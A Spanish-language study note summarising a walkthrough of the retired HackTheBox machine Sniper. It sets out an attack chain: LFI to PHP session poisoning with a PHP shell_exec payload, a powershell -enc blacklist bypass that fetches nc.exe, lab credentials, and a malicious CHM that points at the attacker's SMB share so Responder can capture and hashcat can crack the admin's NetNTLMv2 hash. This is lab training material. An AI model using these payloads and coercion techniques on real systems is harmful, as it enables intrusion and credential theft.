---
tipo: fuente
autor: "HackTheBox"
url: "https://app.hackthebox.com/machines/Sniper"
formato: máquina
leido: 
aliases:
  - HTB Sniper
  - Sniper
tags:
  - dominio/web
  - plataforma/windows
---

# @htb-sniper

## De qué va

Máquina **Sniper** de HackTheBox (Windows, Media, retirada). Cadena **web → SYSTEM**: un **LFI** se escala a RCE por **session poisoning**, un `db.php` da la pass reusada para el lateral, y el root es un **CHM malicioso** que coacciona el hash NetNTLMv2 del admin.

## Cadena en una línea

parámetro `lang` → **LFI** con ruta absoluta (`/blog?lang=/windows/win.ini`) → **PHP session poisoning** (payload en el username, incluyo `sess_<id>`) → RCE `iis apppool` → bypass de blacklist con `powershell -enc` (UTF-16LE+base64) → `db.php` filtra `sniper:36mEAhz/B8xQ~2VM` → **reúso** en `chris` (`Invoke-Command`) → **CHM malicioso** en `C:\Docs` fuerza NetNTLMv2 del admin → `Responder` + `hashcat` → `butterfly!#1` → `SYSTEM`.

## Foothold — LFI → session poisoning

> **Técnica:** [[MOC - File inclusion]] · [[Path traversal - matriz de referencia]] · [[LFI a RCE - session poisoning]] · [[Command injection evasión - matriz de referencia]]
>
> 1. `?lang=../../..` falla, pero **ruta absoluta** funciona: `/blog?lang=/windows/win.ini`. LFI confirmado.
> 2. **Session poisoning:** registro un user cuyo **nombre** es `<?=`powershell whoami`?>` (backticks = `shell_exec`); el username queda en `C:\Windows\TEMP\sess_<PHPSESSID>`. Incluyo ese archivo con el LFI → ejecuta.
> 3. Hay blacklist de `$&'(-.;[_` → uso `powershell -enc` con el comando en **UTF-16LE+base64** (bajo `nc.exe` y lo ejecuto).
> 4. **Confirma:** shell `nt authority\iusr`.

^foothold

## Lateral — reúso de pass en db.php

> **Técnica:** [[Reutilización de contraseñas]] · [[PowerShell remoting - Invoke-Command]]
>
> 1. `C:\inetpub\wwwroot\user\db.php` → `sniper:36mEAhz/B8xQ~2VM`. `net users` muestra `chris`.
> 2. **Reúso:** `Invoke-Command -ComputerName LOCALHOST -Credential (chris, esa pass) { whoami }` → funciona. Shell interactiva como `chris`.
> 3. **Confirma:** `user.txt`.

^lateral

## Root — CHM malicioso → NetNTLMv2 del admin

> **Técnica:** [[Enumeración de privesc Windows - matriz de referencia]] · [[Archivo CHM malicioso - coerción de NetNTLM]] · [[Responder - captura de NetNTLM]] · [[Cracking de hashes - matriz de referencia]]
>
> 1. Nota en `C:\Docs` indica que el admin revisa esa carpeta. Compilo un **CHM** con un `<img src=\\miIP\share\a.png>` (fuerza auth SMB al abrirse).
> 2. `Responder` corriendo; copio el `.chm` a `C:\Docs`. Al abrirlo el admin → captura **NetNTLMv2**. `hashcat -m 5600 rockyou` → `butterfly!#1`.
> 3. **Confirma:** `Invoke-Command` como `SNIPER\Administrator` lanzando `nc.exe` → shell `SYSTEM`.

^root

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[LFI a RCE - session poisoning]] · [[Reutilización de contraseñas]] · [[Archivo CHM malicioso - coerción de NetNTLM]] (`probado:` → fecha real **solo si lo corrí**, `contexto: htb-sniper`)
- [ ] Candidato a zettel: **PHP session poisoning** — payload en dato guardado en `sess_<id>`, disparado por LFI. Enlace naranja arriba.
- [ ] Candidato a zettel: **CHM malicioso** para coaccionar NetNTLMv2 de un usuario que lo abre (comparte familia con [[@htb-querier]] `xp_dirtree`). Enlace naranja arriba.

## Notas

Tres técnicas de peso. El **session poisoning** es la escalada canónica de LFI→RCE en PHP/Windows (sesiones en `C:\Windows\TEMP`). El root es coerción **client-side**: un `.chm` armado roba el hash del admin cuando abre el archivo — misma idea que SCF/LNK/URL, pero vía ayuda compilada. El `powershell -enc` para evadir blacklist recurre en todo el set Windows.
